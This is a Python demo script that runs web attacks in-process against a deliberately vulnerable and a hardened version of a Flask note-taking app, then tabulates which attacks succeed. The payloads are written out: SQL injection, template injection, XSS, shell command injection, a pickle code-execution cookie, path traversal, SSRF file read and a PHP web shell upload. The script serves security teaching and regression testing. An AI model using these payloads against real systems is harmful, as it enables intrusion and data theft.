#!/usr/bin/env python3
"""
attack_demo.py - runs the same set of attacks against the vulnerable and the
secure version of NoteKeeper and prints whether each attack worked.

Everything runs in-process with Flask's test client and a throw-away
database, so no server is started and nothing leaves the machine.

    python demo/attack_demo.py
"""
import base64
import io
import os
import pickle
import re
import sys
import tempfile

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
os.environ.setdefault("NOTEKEEPER_ADMIN_PASSWORD", "Very-Long-Admin-Passw0rd")

from secure_app import app as secure_module          # noqa: E402
from vulnerable_app import app as vulnerable_module  # noqa: E402

GREEN, RED, BOLD, RESET = "\033[32m", "\033[31m", "\033[1m", "\033[0m"
if not sys.stdout.isatty():
    GREEN = RED = BOLD = RESET = ""


class Target:
    """Wraps a test client and hides the CSRF token handling of the secure app."""

    def __init__(self, module):
        self.module = module
        self.tmp = tempfile.TemporaryDirectory()
        module.app.config.update(TESTING=True, DATABASE=os.path.join(self.tmp.name, "demo.db"),
                                 UPLOAD_FOLDER=os.path.join(self.tmp.name, "uploads"))
        if hasattr(module, "_failed_logins"):
            module._failed_logins.clear()
        module.init_db()
        self.client = module.app.test_client()

    def token(self, path="/login"):
        html = self.client.get(path).get_data(as_text=True)
        m = re.search(r'name="csrf_token" value="([^"]+)"', html)
        return m.group(1) if m else ""

    def post(self, path, data, page=None, **kwargs):
        data = dict(data)
        data["csrf_token"] = self.token(page or path)
        return self.client.post(path, data=data, **kwargs)

    def get(self, path, **kwargs):
        return self.client.get(path, **kwargs)

    def login_as(self, username, password="Correct-Horse-9"):
        self.post("/register", {"username": username, "password": password})
        return self.post("/login", {"username": username, "password": password})

    def logout(self):
        self.client.delete_cookie("is_admin")
        if self.module is secure_module:
            self.post("/logout", {}, page="/")
        else:
            self.get("/logout")


def text(resp):
    return resp.get_data(as_text=True)


# ---------------------------------------------------------------------------
# attacks: each returns True if the attack succeeded
# ---------------------------------------------------------------------------
def sqli_login_bypass(t):
    t.post("/login", {"username": "admin' --", "password": "wrong"})
    ok = "Welcome, admin" in text(t.get("/"))
    t.logout()
    return ok


def sqli_union_dump(t):
    t.login_as("eve")
    q = "zzz' UNION SELECT id, username || ':' || password FROM users --"
    ok = "admin:" in text(t.get("/search", query_string={"q": q}))
    t.logout()
    return ok


def ssti(t):
    t.login_as("eve")
    ok = "Results for: 49" in text(t.get("/search", query_string={"q": "{{7*7}}"}))
    t.logout()
    return ok


def stored_xss(t):
    t.login_as("eve")
    t.post("/notes/new", {"title": "xss", "body": "<img src=x onerror=alert(1)>"}, page="/")
    html = "".join(text(t.get(f"/notes/{i}")) for i in range(1, 4))
    t.logout()
    return "<img src=x onerror=alert(1)>" in html


def idor(t):
    t.login_as("eve")
    html = text(t.get("/notes/1"))
    t.logout()
    return "Pr0d-Passw0rd!" in html or "private-admin-note" in html


def command_injection(t):
    t.login_as("eve")
    html = text(t.post("/tools", {"tool": "ping", "host": "127.0.0.1 -c 0; echo PWNED_$((6*7))"}))
    t.logout()
    return "PWNED_42" in html


def eval_injection(t):
    t.login_as("eve")
    html = text(t.post("/tools", {"tool": "calc", "expression": "__import__('os').getpid()"}))
    t.logout()
    return "<pre>" in html and "Invalid input" not in html


def ssrf(t):
    t.login_as("eve")
    html = text(t.post("/tools", {"tool": "preview", "url": "file:///etc/hostname"}))
    t.logout()
    return "<pre>" in html


def pickle_rce(t):
    class Exploit:
        def __reduce__(self):
            return (eval, ("{'theme': 'RCE-' + str(6*7)}",))
    t.login_as("eve")
    t.client.set_cookie("prefs", base64.b64encode(pickle.dumps(Exploit())).decode())
    ok = "RCE-42" in text(t.get("/"))
    t.client.delete_cookie("prefs")
    t.logout()
    return ok


def path_traversal(t):
    t.login_as("eve")
    # in a normal run the upload folder sits next to app.py, so "../app.py" works;
    # here the demo uses a temp folder, so the absolute path of app.py is sent instead
    resp = t.get("/download", query_string={"name": os.path.abspath(t.module.__file__)})
    t.logout()
    return resp.status_code == 200 and b"Flask" in resp.data


def malicious_upload(t):
    t.login_as("eve")
    t.post("/files", {"file": (io.BytesIO(b"<?php system($_GET['c']); ?>"), "shell.php")},
           content_type="multipart/form-data")
    t.logout()
    return any(n.endswith("shell.php") for n in os.listdir(t.module.app.config["UPLOAD_FOLDER"]))


def admin_cookie(t):
    t.login_as("eve")
    t.client.set_cookie("is_admin", "1")
    ok = t.get("/admin").status_code == 200
    t.logout()
    return ok


def open_redirect(t):
    t.post("/register", {"username": "victim", "password": "Correct-Horse-9"})
    resp = t.post("/login?next=https://evil.example/", {"username": "victim", "password": "Correct-Horse-9"},
                  page="/login")
    t.logout()
    return resp.headers.get("Location", "").startswith("https://evil.example")


def csrf(t):
    t.login_as("eve")
    resp = t.client.post("/notes/new", data={"title": "csrf", "body": "posted from evil.example"})
    t.logout()
    return resp.status_code == 302


def reset_token_leak(t):
    return "debug:" in text(t.post("/reset", {"username": "admin"}))


def stack_trace(t):
    t.login_as("eve")
    html = text(t.get("/notes/abc"))
    t.logout()
    return "Traceback" in html


ATTACKS = [
    ("F-02", "SQL injection - login bypass as admin", sqli_login_bypass),
    ("F-02", "SQL injection - UNION dump of password hashes", sqli_union_dump),
    ("F-03", "Server-side template injection {{7*7}}", ssti),
    ("F-03", "Stored XSS in a note", stored_xss),
    ("F-05", "OS command injection in ping tool", command_injection),
    ("F-06", "Code injection through eval() calculator", eval_injection),
    ("F-07", "Pickle cookie -> code execution", pickle_rce),
    ("F-08", "Path traversal - download app.py source", path_traversal),
    ("F-09", "SSRF / local file read via link preview", ssrf),
    ("F-10", "IDOR - read another user's note", idor),
    ("F-11", "Forged is_admin cookie -> admin panel", admin_cookie),
    ("F-12", "Open redirect after login", open_redirect),
    ("F-13", "Password reset code shown in page", reset_token_leak),
    ("F-14", "Upload a .php web shell", malicious_upload),
    ("F-15", "Cross-site request forgery (no token)", csrf),
    ("F-17", "Stack trace returned to the browser", stack_trace),
]


def main():
    vuln, secure = Target(vulnerable_module), Target(secure_module)
    print(f"{BOLD}{'ID':<6}{'Attack':<50}{'Vulnerable app':<18}{'Secure app'}{RESET}")
    print("-" * 88)
    stats = [0, 0]
    for fid, name, attack in ATTACKS:
        row = []
        for i, target in enumerate((vuln, secure)):
            try:
                success = attack(target)
            except Exception as exc:  # an exception means the attack did not go through
                success = False
                if target is vuln:
                    print(f"   (error while attacking vulnerable app: {exc})")
            stats[i] += success
            label = f"{RED}EXPLOITED{RESET}" if success else f"{GREEN}blocked{RESET}"
            row.append(label + " " * (18 - len("EXPLOITED" if success else "blocked")))
        print(f"{fid:<6}{name:<50}{row[0]}{row[1]}")
    print("-" * 88)
    print(f"Attacks that worked: vulnerable app {stats[0]}/{len(ATTACKS)}, "
          f"secure app {stats[1]}/{len(ATTACKS)}")
    return 0 if stats[1] == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
